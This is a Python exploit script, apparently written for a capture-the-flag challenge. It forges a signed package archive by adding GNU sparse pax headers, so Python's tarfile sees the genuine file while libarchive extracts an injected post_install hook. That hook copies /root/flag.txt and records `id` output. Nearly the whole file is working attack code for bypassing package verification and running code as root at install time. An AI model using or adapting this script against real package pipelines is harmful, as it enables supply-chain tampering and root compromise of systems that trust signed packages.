# usage: pax00.py <signed.pkg.tar.xz> <out.tar> <member-to-replace> [libarchive-name]
# The chosen member becomes a plain type-0 member preceded by a pax header with GNU sparse
# 0.0 keys (numblocks/offset/numbytes, no GNU.sparse.size). Python tarfile ignores those keys
# but applies GNU.sparse.realsize as the size, so it reads only the genuine first chunk.
# libarchive builds the sparse map [(0,n),(0,n)] and writes the evil second chunk over it.
# With a 4th arg, GNU.sparse.name (libarchive always prefers it) renames the member on disk,
# while a later path= record wins in tarfile.
import io, lzma, sys, tarfile
src, out, target = sys.argv[1:4]; disk_name = sys.argv[4] if len(sys.argv) > 4 else None
import os; o = os.environ.get("OUT", "/tmp/flag.txt"); evil = f"post_install(){{ cp /root/flag.txt {o}; chmod 644 {o}; id > {o}.id; }}\n".encode()
def rec(k, v):
    s = f" {k}={v}\n"; n = len(s) + 1
    while len(str(n)) + len(s) != n: n += 1
    return (str(n) + s).encode()
def hdr(name, typ, size):
    b = bytearray(512); b[0:len(name)] = name
    b[100:108] = b"0000644\0"; b[108:116] = b"0000000\0"; b[116:124] = b"0000000\0"
    b[124:136] = ("%011o\0" % size).encode(); b[136:148] = b"14732275600\0"
    b[156:157] = typ; b[257:263] = b"ustar\0"; b[263:265] = b"00"; b[265:269] = b"root"; b[297:301] = b"root"
    b[148:156] = b" " * 8; b[148:156] = ("%06o\0 " % sum(b)).encode(); return bytes(b)
def blk(d): return d + b"\0" * (-len(d) % 512)
t = tarfile.open(fileobj=io.BytesIO(lzma.decompress(open(src, "rb").read())))
buf = io.BytesIO(); w = tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT)
for m in t.getmembers():
    if m.name == target:
        good = t.extractfile(m).read(); n = len(good)
        e = evil + b"#" * (n - len(evil) - 1) + b"\n"
        pax = b""
        if disk_name: pax += rec("GNU.sparse.name", disk_name) + rec("path", target)
        pax += rec("GNU.sparse.numblocks", 2) + rec("GNU.sparse.offset", 0) + rec("GNU.sparse.numbytes", n) \
             + rec("GNU.sparse.offset", 0) + rec("GNU.sparse.numbytes", n) + rec("GNU.sparse.realsize", n)
        body = good + e
        raw = hdr(b"PaxHeader/x", b"x", len(pax)) + blk(pax) + hdr(target.encode(), b"0", len(body)) + blk(body)
        w.fileobj.write(raw); w.offset += len(raw)
    else:
        w.addfile(m, t.extractfile(m) if m.isfile() else None)
w.close(); open(out, "wb").write(buf.getvalue())
ms = tarfile.open(out).getmembers()
print("tarfile sees:", [(x.name, x.type, x.size, x.sparse) for x in ms])
